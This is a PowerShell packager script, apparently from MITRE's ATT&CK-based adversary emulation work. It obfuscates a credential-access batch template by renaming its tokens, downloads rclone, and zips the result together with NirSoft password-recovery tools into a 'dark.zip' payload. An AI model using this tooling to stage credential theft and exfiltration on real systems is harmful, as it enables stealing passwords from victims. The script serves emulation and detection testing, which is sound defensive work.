# ---------------------------------------------------------------------------
# packager.ps1 - Packages the malicious scripts and credential access tools

# Copyright 2020-2026 MITRE. Approved for public release. Document number 26-2680.
# Licensed under the Apache License, Version 2.0 (the 'License'); you may not use this file except in compliance with the License. You may obtain a copy of the License at

# http://www.apache.org/licenses/LICENSE-2.0

# Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an 'AS IS' BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

# This project makes use of ATT&CK®
# ATT&CK Terms of Use - https://attack.mitre.org/resources/terms-of-use/ 

# Usage: powershell -file packager.ps1 
#                              -SourceDir SOURCE_DIRECTORY
#                              -OutputDir OUTPUT_DIRECTORY

# --------------------------------------------------------------------------- 

<#
.Description

Packages the malicious scripts and credential access tools

Obfuscates the batch script template dark.bat.template from the
source directory and saves it as !dark.bat in the dest dir.
Also zips up cred access executables in the source dir along with the obfuscated
batch script.

.Parameter SourceDir

Source directory containing files to package

.Parameter OutputDir

Output directory name

#>
Param(
    [Parameter(Mandatory=$true)][String]$SourceDir,
    [Parameter(Mandatory=$true)][String]$OutputDir
)

$LetterSet = (65..90) + (97..122);

# Generates random tokens to replace variables and function names
function RandomizeTokens([string]$InputText, [int]$MinTokenLen, [int]$MaxTokenLen, [string[]]$ToTokenize) {
    $curr = $InputText;
    $TokenSet = New-Object System.Collections.Generic.HashSet[string];
    $TokensToObf | %{
        $RandomTokenLength = $(Get-Random -Minimum $MinTokenLen -Maximum $MaxTokenLen);
        # Chance of name collision is small, but better safe than sorry
        do {
            $RandomToken = ($LetterSet | Get-Random -Count $RandomTokenLength | %{ [char]$_ }) -join '';
        } while ($TokenSet.Contains($RandomToken));
        $TokenSet.Add($RandomToken) | Out-Null;
        $curr = $curr.Replace("$_", "$RandomToken");
    };
    return $curr;
}

Write-Host "[Step 4 Cred Access Packager] Source directory: $SourceDir";
Write-Host "[Step 4 Cred Access Packager] Base output directory: $OutputDir";
mkdir "$OutputDir" -force;

# Populate batch script template
$BatchScript = Join-Path "$SourceDir" "dark.bat.template";
$BatchScriptText = (Get-Content "$BatchScript" | ?{
    # Remove lines starting with :: comments
    -not $_.TrimStart().StartsWith("::")
}) -join "`r`n";

# Obfuscate variables and function names in batch script
$TokensToObf = @(
    "REGKEYPLACEHOLDER1",
    "REGKEYPLACEHOLDER2",
    "REGVALPLACEHOLDER1",
    "REGVALPLACEHOLDER2",
    "REGTYPEPLACEHOLDER",
    "REGADDCOMMAND",
    "CDCOMMAND",
    "STARTCOMMAND",
    "NETPASSBINARY",
    "WEBBROWSERPASSBINARY",
    "MKDIRCOMMAND",
    "DELCOMMAND",
    "LOGGINGDIR",
    "LOGGINGSUBDIR",
    "CFGWILDCARD",
    "STEXTARG",
    "NETPASSOUTPUT",
    "WEBPASSVIEWOUTPUT",
    "BACKSLASHVAR",
    "FORWARDSLASHVAR",
    "FFLAGVAR",
    "VFLAGVAR",
    "DFLAGVAR",
    "TFLAGVAR",
    "EXTENSIONEXE",
    "EXTENSIONTXT",
    "PASSTEXTVAR"
);
$BatchScriptText = $(RandomizeTokens $BatchScriptText 4 7 $TokensToObf);

Write-Host "[Step 4 Cred Access Packager] Obfuscated batch script: $BatchScript";

# Save obfuscated batch script
$ObfuscatedBatchScriptPath = Join-Path "$OutputDir" "!dark.bat";
$BatchScriptText | Out-File -Encoding Ascii -FilePath "$ObfuscatedBatchScriptPath";
Write-Host "[Step 4 Cred Access Packager] Wrote obfuscated batch script to: $ObfuscatedBatchScriptPath";

# Copy executables to dest dir and zip up
$detectionCredAccessPayloads = @(
    "netpass.exe",
    "NstBasic.exe",
    "sqlite3.dll",
    "WebBrowserPassView.exe"
);
$detectionCredAccessPayloads | %{
    $sourcePath = Join-Path "$SourceDir" "$_";
    Copy-Item "$sourcePath" "$OutputDir" -Force;
};
$detectionCredAccessPayloads += "!dark.bat";
$detectionCredAccessPayloads += "rclone.exe";
$oldWorkingDir = "$pwd";
cd "$OutputDir";

# Download rclone
curl.exe https://downloads.rclone.org/v1.74.3/rclone-v1.74.3-windows-amd64.zip -o rclone.zip;
Expand-Archive rclone.zip;
mv "rclone\rclone-v1.74.3-windows-amd64\rclone.exe" "rclone.exe";
rm -recurse -force rclone;
rm -force rclone.zip;

Compress-Archive -Path $detectionCredAccessPayloads -DestinationPath "dark.zip" -Force;
cd "$oldWorkingDir";